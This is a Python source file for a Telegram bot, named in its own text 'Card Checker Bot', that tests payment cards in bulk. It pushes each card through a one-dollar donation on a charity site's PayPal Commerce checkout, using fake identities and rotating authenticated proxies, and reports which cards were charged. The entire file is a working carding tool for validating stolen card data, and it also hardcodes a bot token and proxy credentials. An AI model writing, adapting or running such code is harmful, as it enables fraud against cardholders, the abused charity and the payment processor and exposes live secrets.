import asyncio
import base64
import random
import re
from dataclasses import dataclass
from typing import Any, Dict, Optional, Tuple, List
from datetime import datetime

import httpx
from faker import Faker
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, ContextTypes, filters


# ==================== Configuration ====================
BOT_TOKEN = "8207958853:AAGx9Te8ZBMI8h-z7RrWqVwWz3dxq_BPCbM"
AUTHORIZED_USER_ID = 1427023555

# Embedded Proxies
EMBEDDED_PROXIES = [
    "dRvwgi4qmoVQ7eBW:GSdSz95JfAzR1Cmh@geo.g-w.info:10080",
    "Maqmd8KB76eFRDPq:UnTNjhG20erQNaOh@geo.g-w.info:10080",
    "82hFEN5ks7kkQ30P:Kbb7KNhFNK7OGbSo@geo.g-w.info:10080",
    "K6QXWSCTTGiP2Hc7:huae7ya9t2tBFY6w@geo.g-w.info:10080",
    "vm6lYzTqDw8MqpSG:i1bWR159aGv5Ox12@geo.g-w.info:10080",
    "almC1sEY5cgZLVrf:O7zyKqF6FtsZGigl@geo.g-w.info:10080",
    "WX3Sv70zBJpvwhzS:Ser7pde7l2RdY9Ds@geo.g-w.info:10080",
    "BA2JZPYJIrvLBr8K:B7WiBvMI20cDK1cZ@geo.g-w.info:10080",
    "QTuqmiq2dVt8x31Y:YMAoa4UrCynWvzVY@geo.g-w.info:10080",
]


# ==================== Proxy Manager ====================
class ProxyManager:
    def __init__(self):
        self.proxies = EMBEDDED_PROXIES
        self.current_index = 0
    
    def get_next_proxy(self) -> Optional[str]:
        """Get next proxy in rotation"""
        if not self.proxies:
            return None
        
        proxy = self.proxies[self.current_index]
        self.current_index = (self.current_index + 1) % len(self.proxies)
        return self._format_proxy(proxy)
    
    def _format_proxy(self, proxy: str) -> str:
        """Format proxy to httpx format"""
        if proxy.startswith('http://') or proxy.startswith('https://'):
            return proxy
        return f"http://{proxy}"
    
    def get_proxy_count(self) -> int:
        """Get total number of proxies"""
        return len(self.proxies)
    
    def get_current_proxy_info(self) -> str:
        """Get current proxy info for display"""
        if not self.proxies:
            return "No proxies"
        return f"Proxy {self.current_index + 1}/{len(self.proxies)}"


# ==================== PayPal Configuration ====================
@dataclass
class PayPalConfig:
    base_url: str = "https://truthful-gratitude.org"
    donation_path: str = "/donate/"
    ajax_endpoint: str = "/wp-admin/admin-ajax.php"


@dataclass
class PayPalContext:
    form_id: str
    prefix: str
    hash: str


# ==================== PayPal Processor ====================
class PayPalCvvProcessor:
    def __init__(self, cfg: PayPalConfig, ctx: PayPalContext, proxy: Optional[str] = None):
        self._cfg = cfg
        self._ctx = ctx
        self._faker = Faker()
        proxies_dict = {"http://": proxy, "https://": proxy} if proxy else None
        self._client = httpx.AsyncClient(
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Referer": f"{cfg.base_url}{cfg.donation_path}",
            },
            proxies=proxies_dict,
            timeout=30.0,
        )

    async def close(self):
        await self._client.aclose()

    def _generate_profile(self) -> Dict[str, str]:
        first = self._faker.first_name()
        last = self._faker.last_name()
        return {
            "first_name": first,
            "last_name": last,
            "email": f"{first.lower()}.{last.lower()}@{self._faker.free_email_domain()}",
            "address1": self._faker.street_address(),
            "address2": "",
            "city": self._faker.city(),
            "state": self._faker.state_abbr(),
            "zip": self._faker.zipcode(),
            "card_name": f"{first} {last}",
        }

    def _build_base_multipart(self, profile: Dict[str, str], amount: str) -> Dict[str, str]:
        fields = {
            "give-honeypot": "",
            "give-form-id-prefix": self._ctx.prefix,
            "give-form-id": self._ctx.form_id,
            "give-form-title": "",
            "give-current-url": f"{self._cfg.base_url}{self._cfg.donation_path}",
            "give-form-url": f"{self._cfg.base_url}{self._cfg.donation_path}",
            "give-form-minimum": amount,
            "give-form-maximum": "999999.99",
            "give-form-hash": self._ctx.hash,
            "give-price-id": "custom",
            "give-amount": amount,
            "give_stripe_payment_method": "",
            "payment-mode": "paypal-commerce",
            "give_first": profile["first_name"],
            "give_last": profile["last_name"],
            "give_email": profile["email"],
            "give_comment": "",
            "card_name": profile["card_name"],
            "card_exp_month": "",
            "card_exp_year": "",
            "billing_country": "US",
            "card_address": profile["address1"],
            "card_address_2": profile["address2"],
            "card_city": profile["city"],
            "card_state": profile["state"],
            "card_zip": profile["zip"],
            "give-gateway": "paypal-commerce",
        }
        return fields

    async def _create_order(self, profile: Dict[str, str], amount: str) -> str:
        form_data = self._build_base_multipart(profile, amount)
        resp = await self._client.post(
            f"{self._cfg.base_url}{self._cfg.ajax_endpoint}",
            params={"action": "give_paypal_commerce_create_order"},
            data=form_data,
        )
        resp.raise_for_status()
        return resp.json()["data"]["id"]

    async def _confirm_payment(self, order_id: str, card: Tuple[str, str, str, str]) -> httpx.Response:
        n, m, y, cvv = card
        # Support both 2-digit (27) and 4-digit (2027) year formats
        if len(y) == 2:
            y = y
        else:
            y = y[-2:]
        payload = {
            "query": """
                mutation payWithCard($token: String!, $card: CardInput!, $phoneNumber: String, $firstName: String, $lastName: String, $shippingAddress: AddressInput, $billingAddress: AddressInput, $email: String, $currencyConversionType: CheckoutCurrencyConversionType, $installmentPlan: InstallmentPlanInput) {
                  approveGuestPaymentWithCreditCard(
                    token: $token
                    card: $card
                    phoneNumber: $phoneNumber
                    firstName: $firstName
                    lastName: $lastName
                    email: $email
                    shippingAddress: $shippingAddress
                    billingAddress: $billingAddress
                    currencyConversionType: $currencyConversionType
                    installmentPlan: $installmentPlan
                  ) {
                    flags {
                      is3DSecureRequired
                    }
                  }
                }
            """,
            "variables": {
                "token": order_id,
                "card": {"cardNumber": n, "expirationDate": f"20{y}-{m}", "securityCode": cvv},
            },
            "operationName": None,
        }
        return await self._client.post(
            "https://www.paypal.com/graphql?ApproveGuestPaymentWithCreditCard",
            json=payload,
            headers={"paypal-client-context": order_id},
        )

    async def _approve_order(self, order_id: str) -> httpx.Response:
        return await self._client.post(
            f"{self._cfg.base_url}{self._cfg.ajax_endpoint}",
            params={"action": "give_paypal_commerce_approve_order"},
            data={"give_paypal_order_id": order_id},
        )

    def _parse_result(self, resp: httpx.Response) -> str:
        try:
            data = resp.json()
            if isinstance(data, dict) and data.get("success") is True:
                return f"Charged - $1 !"
            return str(data.get("data", {}).get("message", "Unknown"))
        except Exception:
            return resp.text[:100]

    async def execute(self, card: Tuple[str, str, str, str], amount: str = "1") -> str:
        try:
            profile = self._generate_profile()
            order_id = await self._create_order(profile, amount)
            confirm_resp = await self._confirm_payment(order_id, card)
            approve_resp = await self._approve_order(order_id)
            result = self._parse_result(approve_resp)
            return result
        except Exception as e:
            return f"Payment Failed: {str(e)[:50]}"


# ==================== Statistics ====================
class CheckerStats:
    def __init__(self):
        self.charged = 0
        self.declined = 0
        self.total = 0
        self.total_cards_to_check = 0
        self.is_running = False
        self.start_time = None
        self.current_card = None
        self.current_status = "Idle"

    def reset(self):
        self.charged = 0
        self.declined = 0
        self.total = 0
        self.total_cards_to_check = 0
        self.start_time = None
        self.current_card = None
        self.current_status = "Idle"

    def start(self, total_cards: int):
        self.is_running = True
        self.start_time = datetime.now()
        self.total_cards_to_check = total_cards
        self.current_status = "Running"

    def increment_charged(self):
        self.charged += 1
        self.total += 1

    def increment_declined(self):
        self.declined += 1
        self.total += 1


# ==================== Global Variables ====================
proxy_manager = ProxyManager()
stats = CheckerStats()
dashboard_message_id = None
checking_task = None


# ==================== Helper Functions ====================
def parse_card(card_str: str) -> Optional[Tuple[str, str, str, str]]:
    """Parse card string to tuple (number, month, year, cvv)"""
    parts = card_str.strip().split("|")
    if len(parts) == 4:
        return tuple(parts)
    return None


def get_dashboard_text() -> str:
    """Generate dashboard text"""
    status = "⚪ Running" if stats.is_running else "⚫ Idle"
    
    elapsed = ""
    if stats.start_time:
        delta = datetime.now() - stats.start_time
        hours, remainder = divmod(int(delta.total_seconds()), 3600)
        minutes, seconds = divmod(remainder, 60)
        elapsed = f"\n⏱ Time: {hours:02d}:{minutes:02d}:{seconds:02d}"
    
    current = f"\n📍 Current: {stats.current_card[:20]}..." if stats.current_card else ""
    progress = f" ({stats.total}/{stats.total_cards_to_check})" if stats.total_cards_to_check > 0 else ""
    
    return f"""
╔═══════════════════════════╗
║   💳 CARD CHECKER BOT   ║
╚═══════════════════════════╝

{status}

🔥 Charged: [{stats.charged}]

❌ Declined: [{stats.declined}]

💀 Total: [{stats.total}]{progress}

🌐 Proxies: {proxy_manager.get_proxy_count()} ({proxy_manager.get_current_proxy_info()}){elapsed}{current}

━━━━━━━━━━━━━━━━━━━━━━━━━━
"""


def get_dashboard_keyboard(is_running: bool) -> InlineKeyboardMarkup:
    """Generate dashboard keyboard"""
    buttons = [[InlineKeyboardButton("⏹ STOP", callback_data="stop")]] if is_running else []
    return InlineKeyboardMarkup(buttons)


async def update_dashboard(context: ContextTypes.DEFAULT_TYPE):
    """Update dashboard message"""
    global dashboard_message_id
    
    if dashboard_message_id:
        try:
            await context.bot.edit_message_text(
                chat_id=AUTHORIZED_USER_ID,
                message_id=dashboard_message_id,
                text=get_dashboard_text(),
                reply_markup=get_dashboard_keyboard(stats.is_running)
            )
        except Exception:
            pass


# ==================== Authorization Decorator ====================
def authorized_only(func):
    """Decorator to check if user is authorized"""
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = update.effective_user.id
        if user_id != AUTHORIZED_USER_ID:
            await update.message.reply_text("❌ Unauthorized access!")
            return
        return await func(update, context)
    return wrapper


# ==================== Bot Commands ====================
@authorized_only
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /start command"""
    welcome_text = """
👋 Welcome to Card Checker Bot!

📋 Available Commands:
• /start - Show this message
• /check <card> - Check single card
• /mass <cards> - Check multiple cards
• /stop - Stop current checking process

📏 Card Format: 
5589660007409807|05|27|508

📁 File Upload:
• Send .txt file with cards (one per line)

🌐 Proxy: 9 proxies loaded and rotating automatically
⏱️ Delay: Fixed 5 seconds between each card

🚀 Ready to start!
"""
    await update.message.reply_text("✅ Bot is active and ready!")
    await update.message.reply_text(welcome_text)


@authorized_only
async def check_single_card(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /check command"""
    if not context.args:
        await update.message.reply_text(
            "✅ Command received!\n\n"
            "Usage: /check <card>\n"
            "Example: /check 5589660007409807|05|27|508"
        )
        return
    
    card_str = " ".join(context.args)
    card = parse_card(card_str)
    
    if not card:
        await update.message.reply_text("❌ Invalid card format! Use: number|month|year|cvv")
        return
    
    await update.message.reply_text("✅ Starting check...")
    await process_cards_list(update, context, [card_str])


@authorized_only
async def check_mass_cards(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /mass command"""
    if not context.args:
        await update.message.reply_text(
            "✅ Command received!\n\n"
            "Usage: /mass <cards>\n"
            "Example:\n"
            "/mass\n"
            "5589660007409807|05|27|508\n"
            "5589660007409808|06|28|123"
        )
        return
    
    cards_text = " ".join(context.args)
    cards = [line.strip() for line in cards_text.split("\n") if line.strip()]
    
    if not cards:
        await update.message.reply_text("❌ No valid cards found!")
        return
    
    await update.message.reply_text(f"✅ Found {len(cards)} cards! Starting check...")
    await process_cards_list(update, context, cards)


@authorized_only
async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stop command"""
    global checking_task
    
    if stats.is_running:
        stats.is_running = False
        if checking_task:
            checking_task.cancel()
            checking_task = None
        await update.message.reply_text("✅ Checking process stopped!")
    else:
        await update.message.reply_text("ℹ️ No checking process is currently running.")


@authorized_only
async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle file uploads"""
    document = update.message.document
    
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ Please send a .txt file!")
        return
    
    await update.message.reply_text("✅ Downloading file...")
    
    file = await context.bot.get_file(document.file_id)
    file_content = await file.download_as_bytearray()
    text = file_content.decode('utf-8')
    
    cards = [line.strip() for line in text.split('\n') if line.strip() and '|' in line]
    
    if not cards:
        await update.message.reply_text("❌ No valid cards found in file!")
        return
    
    await update.message.reply_text(f"✅ Found {len(cards)} cards in file!\n🚀 Starting check...")
    await process_cards_list(update, context, cards)


async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle button callbacks"""
    query = update.callback_query
    await query.answer()
    
    if query.data == "stop":
        global checking_task
        if stats.is_running:
            stats.is_running = False
            if checking_task:
                checking_task.cancel()
                checking_task = None
            await query.message.reply_text("✅ Checking process stopped!")
            await update_dashboard(context)


async def process_cards_list(update: Update, context: ContextTypes.DEFAULT_TYPE, cards: List[str]):
    """Process list of cards"""
    global dashboard_message_id, checking_task
    
    stats.reset()
    stats.start(len(cards))
    
    # Send initial dashboard
    dashboard_msg = await update.message.reply_text(
        get_dashboard_text(),
        reply_markup=get_dashboard_keyboard(True)
    )
    dashboard_message_id = dashboard_msg.message_id
    
    cfg = PayPalConfig()
    ctx = PayPalContext(form_id="1", prefix="1-1", hash="abc123")
    
    for i, card_str in enumerate(cards, 1):
        if not stats.is_running:
            break
        
        card = parse_card(card_str)
        if not card:
            continue
        
        stats.current_card = card_str
        stats.current_status = f"Checking {i}/{len(cards)}"
        await update_dashboard(context)
        
        proxy = proxy_manager.get_next_proxy()
        processor = PayPalCvvProcessor(cfg, ctx, proxy)
        
        try:
            result = await processor.execute(card)
            await processor.close()
            
            is_charged = result.startswith("Charged - $") and "!" in result
            
            if is_charged:
                stats.increment_charged()
                await update.message.reply_text(
                    f"✅ CHARGED 🔥 [{stats.charged}/{stats.total}]\n\n"
                    f"💳 Card: {card_str}\n"
                    f"📊 Response: {result}\n"
                    f"⏰ Time: {datetime.now().strftime('%H:%M:%S')}\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━"
                )
            else:
                stats.increment_declined()
        
        except Exception as e:
            stats.increment_declined()
        
        await update_dashboard(context)
        
        # Fixed 5 seconds delay
        if i < len(cards) and stats.is_running:
            await asyncio.sleep(5)
    
    stats.is_running = False
    stats.current_card = None
    stats.current_status = "Completed"
    await update_dashboard(context)
    
    await update.message.reply_text(
        f"✅ Checking completed!\n\n"
        f"🔥 Charged: {stats.charged}\n"
        f"❌ Declined: {stats.declined}\n"
        f"💀 Total: {stats.total}"
    )


# ==================== Main Function ====================
async def main():
    """Main function to run the bot"""
    print("🤖 Starting Telegram Card Checker Bot...")
    print(f"🔐 Authorized User ID: {AUTHORIZED_USER_ID}")
    print(f"🌐 Loaded {len(EMBEDDED_PROXIES)} embedded proxies")
    
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Register handlers
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("check", check_single_card))
    application.add_handler(CommandHandler("mass", check_mass_cards))
    application.add_handler(CommandHandler("stop", stop_command))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    application.add_handler(CallbackQueryHandler(button_callback))
    
    print("✅ Bot started successfully!")
    print("🔗 Open Telegram and send /start to your bot")
    print("🌐 Proxy rotation enabled!")
    print("⏱️ Fixed delay: 5 seconds between each card")
    print("⏹ Press Ctrl+C to stop the bot\n")
    
    # Start bot
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    asyncio.run(main())
